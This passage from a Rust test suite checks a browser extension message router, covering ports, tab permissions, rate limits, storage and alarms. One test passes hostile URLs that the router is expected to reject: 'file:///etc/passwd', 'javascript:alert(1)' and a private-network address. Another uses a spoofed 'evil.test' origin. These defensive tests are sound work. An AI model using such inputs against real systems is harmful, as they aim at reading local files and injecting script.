    assert!(out.contains(&Out::ActionChanged(ID.into())));
    w.send(BACKGROUND, json!({"id": 2, "call": "action.setBadgeText", "args": [{"text": "7", "tabId": 1}]}), now);
    w.send(BACKGROUND, json!({"id": 3, "call": "action.setBadgeBackgroundColor", "args": [{"color": "#f00"}]}), now);
    let long = posts(&w.send(BACKGROUND, json!({"id": 4, "call": "action.setBadgeText", "args": [{"text": "12345"}]}), now));
    assert!(long[0].1["error"].is_string());
    assert_eq!(w.router.action(ID, Some(1)).badge_text, "7");
    let global = w.router.action(ID, Some(2));
    assert_eq!((global.badge_text.as_str(), global.badge_color, global.title.as_str()), ("12", Some([255, 0, 0, 255]), "Helper"));
    w.router.tab_closed(1);
    assert_eq!(w.router.action(ID, Some(1)).badge_text, "12");
}

#[test]
fn unanswered_calls_expire_and_are_capped() {
    let mut w = world(json!({}));
    let now = Instant::now();
    w.send(CONTENT, json!({"id": 1, "call": "runtime.sendMessage", "args": [1]}), now);
    w.router.page_opened(ID, PageKind::Background, now);
    w.send(BACKGROUND, json!({"id": null, "call": "ready", "args": []}), now);
    assert!(w.router.tick(&env_of(&w.tabs, now + Duration::from_secs(29))).is_empty());
    let out = w.router.tick(&env_of(&w.tabs, now + REPLY_TIMEOUT));
    assert_eq!(
        posts(&out),
        [(Target::Frame { tab: 1, frame: FrameId::MAIN }, json!({"id": 1, "error": "The message port closed before a response was received."}))]
    );
    let later = now + REPLY_TIMEOUT + Duration::from_secs(1);
    for n in 0..MAX_DELIVERIES as u64 {
        w.send(BACKGROUND, json!({"id": n, "call": "tabs.sendMessage", "args": [1, n]}), later + Duration::from_secs(n / MAX_RATE as u64));
    }
    let over = posts(&w.send(BACKGROUND, json!({"id": 999, "call": "tabs.sendMessage", "args": [1, "x"]}), later + Duration::from_secs(5)));
    assert_eq!(over[0].1["error"], "Too many messages are waiting for an answer.");
}

#[test]
fn the_background_stays_up_only_for_events_to_it() {
    let mut w = world(json!({}));
    let now = Instant::now();
    w.send(CONTENT, json!({"id": null, "call": "runtime.sendMessage", "args": [1]}), now);
    w.router.page_opened(ID, PageKind::Background, now);
    w.send(BACKGROUND, json!({"id": null, "call": "ready", "args": []}), now);
    for s in 1..40 {
        w.send(BACKGROUND, json!({"id": s, "call": "storage.get", "args": [null]}), now + Duration::from_secs(s));
    }
    assert_eq!(w.router.tick(&env_of(&w.tabs, now + Duration::from_secs(40))), [Out::StopBackground(ID.into())]);
}

#[test]
fn a_tab_answer_without_a_value_waits_for_the_other_frames() {
    let mut w = world(json!({}));
    let now = Instant::now();
    let sent = posts(&w.send(BACKGROUND, json!({"id": 4, "call": "tabs.sendMessage", "args": [1, "hi"]}), now));
    assert_eq!(sent[0].0, Target::Tab(1));
    let delivery = sent[0].1["delivery"].clone();
    assert!(w.send(CONTENT, json!({"id": null, "call": "reply", "args": [delivery, null]}), now).is_empty());
    let frame = Sender { install_id: ID.into(), from: From::Tab { tab: 1, frame: FrameId(5) }, origin: Some(url("https://cdn.shop.test")) };
    let env = Env { locked: &|_| false, tabs: &w.tabs, access: &granted, store: None, now };
    let answer = posts(&w.router.handle(&frame, &json!({"id": null, "call": "reply", "args": [delivery, "real"]}).to_string(), &env));
    assert_eq!(answer, [(Target::Page(PageKind::Background), json!({"id": 4, "result": "real"}))]);
    let sent = posts(&w.send(BACKGROUND, json!({"id": 5, "call": "tabs.sendMessage", "args": [1, "hi"]}), now));
    w.send(CONTENT, json!({"id": null, "call": "reply", "args": [sent[0].1["delivery"], null]}), now);
    let settled = posts(&w.router.tick(&env_of(&w.tabs, now + Duration::from_secs(1))));
    assert_eq!(settled, [(Target::Page(PageKind::Background), json!({"id": 5, "result": null}))]);
}

#[test]
fn badges_need_an_open_tab_and_main_frames_their_tab_origin() {
    let mut w = world(json!({"action": {"default_title": "Helper"}}));
    let now = Instant::now();
    let gone = posts(&w.send(BACKGROUND, json!({"id": 1, "call": "action.setBadgeText", "args": [{"text": "1", "tabId": 99}]}), now));
    assert!(gone[0].1["error"].is_string());
    assert_eq!(w.router.action(ID, Some(99)).badge_text, "");
    let get = json!({"id": 1, "call": "storage.get", "args": [null]}).to_string();
    let env = Env { locked: &|_| false, tabs: &w.tabs, access: &granted, store: None, now };
    let main = |origin: &str| Sender { install_id: ID.into(), from: CONTENT, origin: Some(url(origin)) };
    assert!(w.router.handle(&main("https://evil.test"), &get, &env).is_empty(), "the engine's origin is not the tab's");
    assert_eq!(posts(&w.router.handle(&main("https://www.shop.test"), &get, &env)).len(), 1);
}

#[test]
fn an_https_only_extension_does_not_reach_the_http_page_of_a_granted_host() {
    let mut w = world(json!({
        "host_permissions": ["https://*.shop.test/*"],
        "content_scripts": [{"matches": ["https://*.shop.test/*"], "js": ["c.js"]}],
    }));
    w.tabs[0].url = Some(url("http://www.shop.test/cart"));
    let now = Instant::now();
    assert!(w.send(CONTENT, json!({"id": 1, "call": "storage.get", "args": [null]}), now).is_empty());
    let sent = posts(&w.send(BACKGROUND, json!({"id": 2, "call": "tabs.sendMessage", "args": [1, "hi"]}), now));
    assert!(sent[0].1["error"].as_str().unwrap().contains("Receiving end"));
    let mut w = world(json!({}));
    w.tabs[0].url = Some(url("http://www.shop.test/cart"));
    assert_eq!(posts(&w.send(CONTENT, json!({"id": 1, "call": "storage.get", "args": [null]}), now)).len(), 1, "a *:// pattern names http");
}

#[test]
fn platform_info_answers_pages_only() {
    let mut w = world(json!({}));
    let now = Instant::now();
    let info = posts(&w.send(BACKGROUND, json!({"id": 1, "call": "runtime.getPlatformInfo", "args": []}), now));
    assert!(info[0].1["result"]["os"].is_string() && info[0].1["result"]["arch"].is_string());
    assert!(posts(&w.send(CONTENT, json!({"id": 2, "call": "runtime.getPlatformInfo", "args": []}), now))[0].1["error"].is_string());
}

const NO_RECEIVER: &str = "Could not establish connection. Receiving end does not exist.";

fn disconnect(port: i64, error: Option<&str>) -> Value {
    json!({"event": "port.onDisconnect", "port": port, "error": error})
}

fn ready_background(w: &mut World, now: Instant) {
    w.router.page_opened(ID, PageKind::Background, now);
    w.send(BACKGROUND, json!({"id": null, "call": "ready", "args": []}), now);
}

#[test]
fn ports_carry_messages_both_ways_and_close_with_their_end() {
    let mut w = world(json!({}));
    let now = Instant::now();
    let open = |w: &mut World, from: From, reference: i64, args: Vec<Value>| {
        let args = [vec![json!(reference)], args].concat();
        posts(&w.send(from, json!({"id": null, "call": "port.open", "args": args}), now))
    };
    assert_eq!(w.send(CONTENT, json!({"id": null, "call": "port.open", "args": [-1, "runtime", "chat"]}), now), [Out::StartBackground(ID.into())]);
    ready_background(&mut w, now);
    let connected = open(&mut w, CONTENT, -2, vec![json!("runtime"), json!("chat")]);
    let (to, event) = &connected[0];
    assert_eq!((*to, &event["event"], &event["name"]), (Target::Page(PageKind::Background), &json!("runtime.onConnect"), &json!("chat")));
    assert_eq!(event["sender"]["tab"]["url"], "https://www.shop.test/cart", "the sender comes from the engine");
    let port = event["port"].as_i64().unwrap();

    let to_background = posts(&w.send(CONTENT, json!({"id": null, "call": "port.post", "args": [-2, {"n": 1}]}), now));
    assert_eq!(to_background, [(Target::Page(PageKind::Background), json!({"event": "port.onMessage", "port": port, "message": {"n": 1}}))]);
    let to_content = posts(&w.send(BACKGROUND, json!({"id": null, "call": "port.post", "args": [port, "back"]}), now));
    assert_eq!(to_content, [(Target::Frame { tab: 1, frame: FrameId::MAIN }, json!({"event": "port.onMessage", "port": -2, "message": "back"}))]);
    let forged = From::Tab { tab: 1, frame: FrameId(3) };
    assert!(w.send(forged, json!({"id": null, "call": "port.post", "args": [-2, "x"]}), now).is_empty(), "a port belongs to the world that opened it");
    assert!(
        w.send(CONTENT, json!({"id": null, "call": "port.post", "args": [port, "x"]}), now).is_empty(),
        "the opener cannot speak with the receiver's number"
    );

    let closed = posts(&w.send(BACKGROUND, json!({"id": null, "call": "port.disconnect", "args": [port]}), now));
    assert_eq!(closed, [(Target::Frame { tab: 1, frame: FrameId::MAIN }, disconnect(-2, None))]);
    assert!(w.send(CONTENT, json!({"id": null, "call": "port.post", "args": [-2, "late"]}), now).is_empty());

    let to_tab = open(&mut w, BACKGROUND, -1, vec![json!("tabs"), json!("n"), json!(1)]);
    assert_eq!(to_tab[0].0, Target::Frame { tab: 1, frame: FrameId::MAIN });
    assert_eq!(to_tab[0].1["sender"], json!({"id": w.package.origin_id, "url": resources::base_url(&w.package.origin_id)}));
    let tab_closed = posts(&w.router.tab_closed(1));
    assert_eq!(tab_closed.len(), 2, "the opening call before the page started left a port too");
    assert!(tab_closed.contains(&(Target::Page(PageKind::Background), disconnect(-1, None))));
    assert!(w.send(BACKGROUND, json!({"id": null, "call": "port.post", "args": [-1, "x"]}), now).is_empty());

    open(&mut w, BACKGROUND, -1, vec![json!("tabs"), json!("n"), json!(1)]);
    assert_eq!(posts(&w.router.navigated(1, "", None)), [(Target::Page(PageKind::Background), disconnect(-1, None))], "a new document ends its frames' ports");

    let opened = open(&mut w, CONTENT, -3, vec![json!("runtime"), json!("again")]);
    assert_eq!(opened.len(), 1);
    let ended = posts(&w.router.page_closed(ID, PageKind::Background, &env_of(&w.tabs, now)));
    assert_eq!(ended, [(Target::Frame { tab: 1, frame: FrameId::MAIN }, disconnect(-3, None))]);

    w.router.page_opened(ID, PageKind::Background, now);
    w.send(BACKGROUND, json!({"id": null, "call": "ready", "args": []}), now);
    let again = open(&mut w, CONTENT, -4, vec![json!("runtime"), json!("idle")]);
    assert_eq!(again.len(), 1);
    let stopped = w.router.tick(&env_of(&w.tabs, now + IDLE));
    assert!(stopped.contains(&Out::StopBackground(ID.into())));
    assert_eq!(posts(&stopped), [(Target::Frame { tab: 1, frame: FrameId::MAIN }, disconnect(-4, None))], "a stopped background ends its ports");

    ready_background(&mut w, now);
    let last = open(&mut w, CONTENT, -5, vec![json!("runtime"), json!("gone")]);
    assert_eq!(last.len(), 1);
    let removed = posts(&w.router.remove(ID, &env_of(&w.tabs, now)));
    assert_eq!(removed, [(Target::Frame { tab: 1, frame: FrameId::MAIN }, disconnect(-5, None))], "the far end hears that the install went");
    assert!(w.send(CONTENT, json!({"id": null, "call": "port.post", "args": [-5, "x"]}), now).is_empty());
}

#[test]
fn a_port_to_an_ungranted_tab_is_refused() {
    let mut w = world(json!({}));
    let now = Instant::now();
    ready_background(&mut w, now);
    for tab in [json!(2), json!(99), json!("1")] {
        let out = posts(&w.send(BACKGROUND, json!({"id": null, "call": "port.open", "args": [-1, "tabs", "n", tab]}), now));
        assert_eq!(out, [(Target::Page(PageKind::Background), disconnect(-1, Some(NO_RECEIVER)))], "{tab}");
    }
    let from_content = posts(&w.send(CONTENT, json!({"id": null, "call": "port.open", "args": [-1, "tabs", "n", 1]}), now));
    assert_eq!(from_content, [(Target::Frame { tab: 1, frame: FrameId::MAIN }, disconnect(-1, Some(NO_RECEIVER)))], "only pages reach tabs");
    let silent = posts(&w.send(CONTENT, json!({"id": null, "call": "port.open", "args": [-1, "runtime", "n"]}), now));
    let port = silent[0].1["port"].as_i64().unwrap();
    let refused = posts(&w.send(BACKGROUND, json!({"id": null, "call": "port.disconnect", "args": [port, true]}), now));
    assert_eq!(refused, [(Target::Frame { tab: 1, frame: FrameId::MAIN }, disconnect(-1, Some(NO_RECEIVER)))], "a receiver without a listener");
    assert!(posts(&w.send(From::Tab { tab: 2, frame: FrameId::MAIN }, json!({"id": null, "call": "port.open", "args": [-1, "runtime", "n"]}), now)).is_empty());
}

#[test]
fn ports_are_capped_and_rate_limited() {
    let mut w = world(json!({}));
    let now = Instant::now();
    ready_background(&mut w, now);
    for n in 1..=MAX_PORTS as i64 {
        let out = posts(&w.send(BACKGROUND, json!({"id": null, "call": "port.open", "args": [-n, "tabs", "n", 1]}), now));
        assert_eq!(out[0].1["event"], "runtime.onConnect");
    }
    let over = posts(&w.send(BACKGROUND, json!({"id": null, "call": "port.open", "args": [-100, "tabs", "n", 1]}), now));
    assert_eq!(over, [(Target::Page(PageKind::Background), disconnect(-100, Some("Too many ports are open.")))]);
    let closed = w.send(BACKGROUND, json!({"id": null, "call": "port.disconnect", "args": [-1]}), now);
    assert_eq!(closed.len(), 1, "a closed port frees its place");

    let mut w = world(json!({}));
    w.send(BACKGROUND, json!({"id": null, "call": "port.open", "args": [-1, "tabs", "n", 1]}), now);
    let post = json!({"id": null, "call": "port.post", "args": [-1, "m"]});
    let delivered = (0..MAX_RATE + 20).filter(|_| !w.send(BACKGROUND, post.clone(), now).is_empty()).count();
    assert_eq!(delivered, MAX_RATE - 1, "port messages count toward the rate limit");
    assert!(!w.send(BACKGROUND, post, now + Duration::from_secs(1)).is_empty());
    let big = format!(r#"{{"id":null,"call":"port.post","args":[-1,"{}"]}}"#, "x".repeat(1 << 20));
    assert!(w.send_raw(BACKGROUND, &big, now + Duration::from_secs(2)).is_empty(), "and the size limit");
}

#[test]
fn a_port_to_a_tab_ends_when_its_grant_does() {
    let mut w = world(json!({}));
    let now = Instant::now();
    ready_background(&mut w, now);
    w.send(BACKGROUND, json!({"id": null, "call": "port.open", "args": [-1, "tabs", "n", 1]}), now);
    let post = json!({"id": null, "call": "port.post", "args": [-1, "secret"]});
    assert_eq!(posts(&w.send(BACKGROUND, post.clone(), now)).len(), 1);
    let denied = |_: &str, _: &str| Access::Denied;
    let env = Env { locked: &|_| false, tabs: &w.tabs, access: &denied, store: None, now };
    let out = posts(&w.router.handle(&Sender { install_id: ID.into(), from: BACKGROUND, origin: None }, &post.to_string(), &env));
    assert_eq!(out, [(Target::Page(PageKind::Background), disconnect(-1, None))], "the ungranted tab hears nothing");
    assert!(w.send(BACKGROUND, post, now).is_empty(), "the port is gone");
}

#[test]
fn a_port_does_not_outlive_its_frames_document() {
    let mut w = world(json!({}));
    let now = Instant::now();
    ready_background(&mut w, now);
    let frame = From::Tab { tab: 1, frame: FrameId(7) };
    let from = |origin: &str| Sender { install_id: ID.into(), from: frame, origin: Some(url(origin)) };
    let open = json!({"id": null, "call": "port.open", "args": [-1, "runtime", "n"]}).to_string();
    let post = json!({"id": null, "call": "port.post", "args": [-1, "x"]}).to_string();
    let env = Env { locked: &|_| false, tabs: &w.tabs, access: &granted, store: None, now };
    assert_eq!(posts(&w.router.handle(&from("https://cdn.shop.test"), &open, &env)).len(), 1);
    assert_eq!(posts(&w.router.handle(&from("https://cdn.shop.test"), &post, &env)).len(), 1);
    let out = posts(&w.router.handle(&from("https://other.shop.test"), &post, &env));
    assert!(
        out.len() == 1 && out[0].0 == Target::Page(PageKind::Background) && out[0].1["event"] == "port.onDisconnect",
        "the next document cannot use the old port: {out:?}"
    );
}

#[test]
fn a_managed_or_refused_call_does_not_hide_stored_items() {
    let mut w = world(json!({}));
    let now = Instant::now();
    let profile = w.router_profile();
    w.store.change_extension_storage(profile, ID, &[("kept".to_owned(), Some("1".to_owned()))]).unwrap();
    for call in ["storage.managed.get", "storage.other.get", "storage.session.get"] {
        w.send(CONTENT, json!({"id": 1, "call": call, "args": [null]}), now);
    }
    let got = posts(&w.send(CONTENT, json!({"id": 2, "call": "storage.local.get", "args": [null]}), now));
    assert_eq!(got[0].1["result"], json!({"kept": 1}));
    let cleared = posts(&w.send(CONTENT, json!({"id": 3, "call": "storage.clear", "args": []}), now));
    assert_eq!(cleared[0].1["changes"]["kept"], json!({"oldValue": 1}));
}

#[test]
fn a_granted_subframe_keeps_its_port_under_an_ungranted_top() {
    let mut w = world(json!({}));
    let now = Instant::now();
    ready_background(&mut w, now);
    let frame = From::Tab { tab: 2, frame: FrameId(7) };
    let widget = Sender { install_id: ID.into(), from: frame, origin: Some(url("https://cdn.shop.test")) };
    let env = Env { locked: &|_| false, tabs: &w.tabs, access: &granted, store: None, now };
    let open = json!({"id": null, "call": "port.open", "args": [-1, "runtime", "n"]}).to_string();
    let port = posts(&w.router.handle(&widget, &open, &env))[0].1["port"].as_i64().unwrap();
    let back = json!({"id": null, "call": "port.post", "args": [port, "hi"]}).to_string();
    let background = Sender { install_id: ID.into(), from: BACKGROUND, origin: None };
    let delivered = posts(&w.router.handle(&background, &back, &env));
    assert_eq!(delivered, [(Target::Frame { tab: 2, frame: FrameId(7) }, json!({"event": "port.onMessage", "port": -1, "message": "hi"}))]);
    let revoked = |_: &str, _: &str| Access::Denied;
    let env = Env { locked: &|_| false, tabs: &w.tabs, access: &revoked, store: None, now };
    let ended = posts(&w.router.handle(&background, &back, &env));
    assert_eq!(ended, [(Target::Page(PageKind::Background), disconnect(port, None))], "revoking the frame's host ends it, and the frame hears nothing");
}

#[test]
fn a_disconnect_does_not_reach_a_tab_that_lost_its_grant() {
    let mut w = world(json!({}));
    let now = Instant::now();
    ready_background(&mut w, now);
    let port = posts(&w.send(CONTENT, json!({"id": null, "call": "port.open", "args": [-1, "runtime", "n"]}), now))[0].1["port"].as_i64().unwrap();
    let close = json!({"id": null, "call": "port.disconnect", "args": [port]}).to_string();
    let denied = |_: &str, _: &str| Access::Denied;
    let env = Env { locked: &|_| false, tabs: &w.tabs, access: &denied, store: None, now };
    let out = w.router.handle(&Sender { install_id: ID.into(), from: BACKGROUND, origin: None }, &close, &env);
    assert!(out.is_empty(), "the ungranted tab hears nothing: {out:?}");
    assert!(w.send(BACKGROUND, json!({"id": null, "call": "port.post", "args": [port, "x"]}), now).is_empty(), "and the port is gone");
}

#[test]
fn a_subframe_port_ends_when_its_top_goes_to_lockdown() {
    let mut w = world(json!({}));
    let now = Instant::now();
    ready_background(&mut w, now);
    let widget = Sender { install_id: ID.into(), from: From::Tab { tab: 2, frame: FrameId(7) }, origin: Some(url("https://cdn.shop.test")) };
    let env = Env { locked: &|_| false, tabs: &w.tabs, access: &granted, store: None, now };
    let open = json!({"id": null, "call": "port.open", "args": [-1, "runtime", "n"]}).to_string();
    let port = posts(&w.router.handle(&widget, &open, &env))[0].1["port"].as_i64().unwrap();
    let back = json!({"id": null, "call": "port.post", "args": [port, "hi"]}).to_string();
    let background = Sender { install_id: ID.into(), from: BACKGROUND, origin: None };
    assert_eq!(posts(&w.router.handle(&background, &back, &env)).len(), 1);
    let locked = |u: &Url| u.host_str() == Some("bank.test");
    let env = Env { locked: &locked, tabs: &w.tabs, access: &granted, store: None, now };
    let out = posts(&w.router.handle(&background, &back, &env));
    assert_eq!(out, [(Target::Page(PageKind::Background), disconnect(port, None))], "the frame hears nothing");
}

fn env_of(tabs: &[TabInfo], now: Instant) -> Env<'_> {
    Env { locked: &|_| false, tabs, access: &granted, store: None, now }
}

#[test]
fn a_tab_that_lost_its_grant_hears_nothing_when_the_background_stops_closes_or_goes() {
    let denied = |_: &str, _: &str| Access::Denied;
    let ended = |how: &dyn Fn(&mut World, Instant, &Env) -> Vec<Out>| {
        let mut w = world(json!({}));
        let now = Instant::now();
        ready_background(&mut w, now);
        w.send(CONTENT, json!({"id": null, "call": "port.open", "args": [-1, "runtime", "n"]}), now);
        let later = now + IDLE;
        let tabs = w.tabs.clone();
        let revoked = Env { locked: &|_| false, tabs: &tabs, access: &denied, store: None, now: later };
        posts(&how(&mut w, later, &revoked))
    };
    assert!(ended(&|w, _, env| w.router.tick(env)).is_empty(), "idle");
    assert!(ended(&|w, _, env| w.router.page_closed(ID, PageKind::Background, env)).is_empty(), "closed");
    assert!(ended(&|w, _, env| w.router.remove(ID, env)).is_empty(), "removed");

    let mut w = world(json!({}));
    let now = Instant::now();
    ready_background(&mut w, now);
    w.send(CONTENT, json!({"id": null, "call": "port.open", "args": [-1, "runtime", "n"]}), now);
    let tabs = w.tabs.clone();
    let out = posts(&w.router.page_closed(ID, PageKind::Background, &env_of(&tabs, now)));
    assert_eq!(out, [(Target::Frame { tab: 1, frame: FrameId::MAIN }, disconnect(-1, None))], "a granted tab still hears it");
}

#[test]
fn tab_events_show_urls_only_of_granted_tabs() {
    let mut w = world(json!({}));
    let now = Instant::now();
    ready_background(&mut w, now);
    let before = w.tabs.clone();
    assert!(w.router.tabs_changed(&env_of(&before, now)).is_empty(), "the first call only records");
    let mut after = before.clone();
    after[0].url = Some(url("https://www.shop.test/pay"));
    after[0].title = "Pay".into();
    after[1].url = Some(url("https://bank.test/login"));
    after[1].title = "Login".into();
    after[1].active = true;
    after[0].active = false;
    after.push(TabInfo {
        id: 3,
        url: Some(url("https://www.shop.test/new")),
        title: "New".into(),
        active: false,
        current_window: true,
        shown: true,
        index: 2,
        ..TabInfo::default()
    });
    after.push(TabInfo {
        id: 4,
        url: Some(url("https://bank.test/new")),
        title: "Secret".into(),
        active: false,
        current_window: true,
        shown: true,
        index: 3,
        ..TabInfo::default()
    });
    let events: Vec<Value> = posts(&w.router.tabs_changed(&env_of(&after, now)))
        .into_iter()
        .map(|(to, v)| {
            assert_eq!(to, Target::Page(PageKind::Background));
            v
        })
        .collect();
    let names: Vec<&str> = events.iter().map(|e| e["event"].as_str().unwrap()).collect();
    assert_eq!(names, ["tabs.onUpdated", "tabs.onUpdated", "tabs.onActivated", "tabs.onCreated", "tabs.onCreated"]);
    let pay = listed(1, 0, false, json!({"url": "https://www.shop.test/pay", "title": "Pay"}));
    assert_eq!(events[0]["args"], json!([1, {"status": "loading", "url": "https://www.shop.test/pay"}, pay]), "a load between two listings is reported");
    assert_eq!(events[1]["args"], json!([1, {"title": "Pay", "status": "complete"}, pay]));
    assert_eq!(events[2]["args"], json!([{"tabId": 2, "windowId": 0}]), "the bank's address change raised nothing but its activation");
    assert_eq!(events[3]["args"], json!([listed(3, 2, false, json!({"url": "https://www.shop.test/new", "title": "New"}))]));
    assert_eq!(events[4]["args"], json!([listed(4, 3, false, json!({}))]), "an ungranted tab shows no address or title");
    let removed = posts(&w.router.tabs_changed(&env_of(&after[..1], now)));
    assert_eq!(removed.iter().map(|(_, v)| v["args"][0].clone()).collect::<Vec<_>>(), [json!(2), json!(3), json!(4)]);
}

#[test]
fn tab_events_are_wanted_only_while_a_page_is_open_and_start_afresh() {
    let mut w = world(json!({}));
    let now = Instant::now();
    assert!(!w.router.listening());
    ready_background(&mut w, now);
    assert!(w.router.listening());
    let tabs = w.tabs.clone();
    w.router.tabs_changed(&env_of(&tabs, now));
    w.router.page_closed(ID, PageKind::Background, &env_of(&tabs, now));
    assert!(!w.router.listening(), "no page, no listing");
    ready_background(&mut w, now);
    let mut after = tabs.clone();
    after.truncate(1);
    let removed = posts(&w.router.tabs_changed(&env_of(&after, now)));
    assert_eq!(removed.len(), 1, "a page's ready seeds the tabs, so what changes after it is heard");
    assert_eq!(removed[0].1["event"], "tabs.onRemoved");
}

#[test]
fn tab_events_skip_lockdown_hosts_and_pages_that_are_not_running() {
    let mut w = world(json!({}));
    let now = Instant::now();
    let tabs = w.tabs.clone();
    w.router.tabs_changed(&env_of(&tabs, now));
    let mut after = tabs.clone();
    after[0].title = "Changed".into();
    assert!(w.router.tabs_changed(&env_of(&after, now)).is_empty(), "no page is started for a tab event");
    ready_background(&mut w, now);
    let locked = Env { locked: &|u| u.host_str() == Some("www.shop.test"), tabs: &tabs, access: &granted, store: None, now };
    after[0].title = "Again".into();
    let quiet = Env { tabs: &after, ..locked };
    assert!(w.router.tabs_changed(&quiet).is_empty(), "a Lockdown host raises nothing");
    assert_eq!(posts(&w.router.tabs_changed(&env_of(&tabs, now))).len(), 1);
}

#[test]
fn tabs_get_answers_one_tab_as_tabs_query_shows_it() {
    let mut w = world(json!({}));
    let now = Instant::now();
    let got = posts(&w.send(BACKGROUND, json!({"id": 1, "call": "tabs.get", "args": [2]}), now));
    assert_eq!(got[0].1["result"], listed(2, 1, false, json!({})));
    let missing = posts(&w.send(BACKGROUND, json!({"id": 2, "call": "tabs.get", "args": [9]}), now));
    assert_eq!(missing[0].1["error"], "No tab with id: 9.");
    let current = posts(&w.send(BACKGROUND, json!({"id": 3, "call": "tabs.getCurrent", "args": []}), now));
    assert_eq!(current[0].1, json!({"id": 3, "result": null}));
}

#[test]
fn tabs_update_remove_and_reload_change_only_tabs_the_install_may_see() {
    let mut w = world(json!({}));
    let (now, step) = (Instant::now(), std::cell::Cell::new(0));
    let call = |w: &mut World, name: &str, args: Value| {
        step.set(step.get() + 1);
        w.send(BACKGROUND, json!({"id": 1, "call": name, "args": args}), now + Duration::from_secs(11 * step.get()))
    };
    let changed = |out: &[Out]| out.iter().filter(|o| matches!(o, Out::UpdateTab { .. } | Out::ReloadTab(_) | Out::CloseTab(_))).count();
    let error = |out: &[Out]| posts(out).last().and_then(|(_, v)| v["error"].as_str().map(str::to_owned));

    let out = call(&mut w, "tabs.update", json!([1, {"url": "https://example.com/", "active": true}]));
    assert!(out.contains(&Out::UpdateTab { tab: 1, url: Some(url("https://example.com/")), active: true }));
    let out = call(&mut w, "tabs.update", json!([{"active": true}]));
    assert!(out.contains(&Out::UpdateTab { tab: 1, url: None, active: true }), "no id means the active tab of the current window");
    assert_eq!(changed(&call(&mut w, "tabs.update", json!([1, {"active": false}]))), 0, "nothing to carry out");

    for (name, args) in [("tabs.update", json!([2, {"url": "https://example.com/"}])), ("tabs.reload", json!([2])), ("tabs.remove", json!([2]))] {
        let out = call(&mut w, name, args);
        assert_eq!((changed(&out), error(&out).as_deref()), (0, Some("No tab with id: 2.")), "{name}: a tab the install may not see");
    }
    assert_eq!(changed(&call(&mut w, "tabs.remove", json!([[1, 2]]))), 0, "all of the tabs or none");
    assert_eq!(changed(&call(&mut w, "tabs.remove", json!(["1"]))), 0, "tabIds are numbers");
    let out = call(&mut w, "tabs.remove", json!([[1, 1]]));
    assert_eq!(out[0], Out::CloseTab(1));
    assert_eq!(changed(&out), 1);
    assert_eq!(changed(&call(&mut w, "tabs.remove", json!([(0..17).collect::<Vec<_>>()]))), 0, "at most MAX_CLOSED tabs");
    for bad in ["http://192.168.1.1/", "file:///etc/passwd", "javascript:alert(1)", "popup.html"] {
        assert_eq!(changed(&call(&mut w, "tabs.update", json!([1, {"url": bad}]))), 0, "{bad}");
    }
    assert_eq!(changed(&call(&mut w, "tabs.reload", json!([1]))), 1);
    assert_eq!(changed(&call(&mut w, "tabs.reload", json!([]))), 1, "the active tab");
    assert_eq!(changed(&w.send(CONTENT, json!({"id": 1, "call": "tabs.remove", "args": [1]}), now)), 0, "pages only");

    let tabs = w.tabs.clone();
    let locked = Env { locked: &|_| true, tabs: &tabs, access: &granted, store: None, now: now + Duration::from_secs(900) };
    let sender = Sender { install_id: ID.into(), from: BACKGROUND, origin: None };
    let out = w.router.handle(&sender, &json!({"id": 1, "call": "tabs.remove", "args": [1]}).to_string(), &locked);
    assert_eq!(changed(&out), 0, "a Lockdown host is never changed");
}

#[test]
fn tabs_reload_never_loads_a_private_network_page() {
    let mut w = world(json!({}));
    let now = Instant::now();
    let mut tabs = w.tabs.clone();
    tabs[0].url = Some(url("https://192.168.1.1/"));
    let every = |_: &str, _: &str| Access::Granted;
    let env = Env { locked: &|_| false, tabs: &tabs, access: &every, store: None, now };
    let sender = Sender { install_id: ID.into(), from: BACKGROUND, origin: None };
    let out = w.router.handle(&sender, &json!({"id": 1, "call": "tabs.reload", "args": [1]}).to_string(), &env);
    assert!(!out.iter().any(|o| matches!(o, Out::ReloadTab(_))), "no reload of a router page: {out:?}");
    assert_eq!(posts(&out).last().map(|(_, v)| v["error"].clone()), Some(json!("tabs.reload: this tab cannot be reloaded.")));
}

#[test]
fn every_navigation_an_extension_starts_shares_one_rate() {
    let mut w = world(json!({"options_ui": {"page": "options.html"}}));
    let now = Instant::now();
    let try_call = |w: &mut World, name: &str, args: Value, at: Duration| {
        let out = w.send(BACKGROUND, json!({"id": 1, "call": name, "args": args}), now + at);
        posts(&out).last().and_then(|(_, v)| v["error"].as_str().map(str::to_owned))
    };
    let (none, second) = (Duration::ZERO, Duration::from_secs(1));
    assert_eq!(try_call(&mut w, "tabs.reload", json!([1]), none), None);
    assert_eq!(try_call(&mut w, "tabs.update", json!([1, {"active": true}]), none), None, "bringing a tab to the front counts");
    assert_eq!(try_call(&mut w, "tabs.remove", json!([1]), none), None, "so does closing one");
    for (name, args) in [
        ("tabs.reload", json!([1])),
        ("tabs.update", json!([1, {"active": true}])),
        ("tabs.remove", json!([1])),
        ("runtime.openOptionsPage", json!([])),
        ("tabs.create", json!([{"url": "https://example.com/"}])),
    ] {
        assert_eq!(try_call(&mut w, name, args, second).as_deref(), Some(&*format!("{name}: too many tabs opened or navigated.")), "{name}");
    }
    assert_eq!(try_call(&mut w, "runtime.openOptionsPage", json!([]), Duration::from_secs(10)), None);
}

#[test]
fn alarms_are_clamped_capped_and_wake_the_background() {
    let mut w = world(json!({"permissions": ["storage", "alarms", "declarativeNetRequest"]}));
    let now = Instant::now();
    let call = |w: &mut World, name: &str, args: Value| posts(&w.send(BACKGROUND, json!({"id": 1, "call": name, "args": args}), now))[0].1.clone();
    let before = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_millis() as u64;
    assert_eq!(call(&mut w, "alarms.create", json!(["once", {"delayInMinutes": 0.01}])), json!({"id": 1, "result": null}));
    call(&mut w, "alarms.create", json!([{"periodInMinutes": 1}]));
    let once = call(&mut w, "alarms.get", json!(["once"]))["result"].clone();
    assert!(once.get("periodInMinutes").is_none());
    let wall = || std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_millis() as u64;
    let (soon, after) = (once["scheduledTime"].as_u64().unwrap(), wall());
    assert!(soon >= before + 30_000 && soon <= after + 30_000, "raised to 30 s: {soon} outside {before}..{after} plus 30 s");
    assert_eq!(call(&mut w, "alarms.get", json!([]))["result"]["periodInMinutes"], 1.0);
    for bad in
        [json!(["x", {}]), json!(["x", {"when": 1, "delayInMinutes": 1}]), json!(["x", {"delayInMinutes": -1}]), json!(["x", {"delayInMinutes": "soon"}])]
    {
        assert!(call(&mut w, "alarms.create", bad)["error"].as_str().unwrap().starts_with("alarms.create:"));
    }

    let tabs = w.tabs.clone();
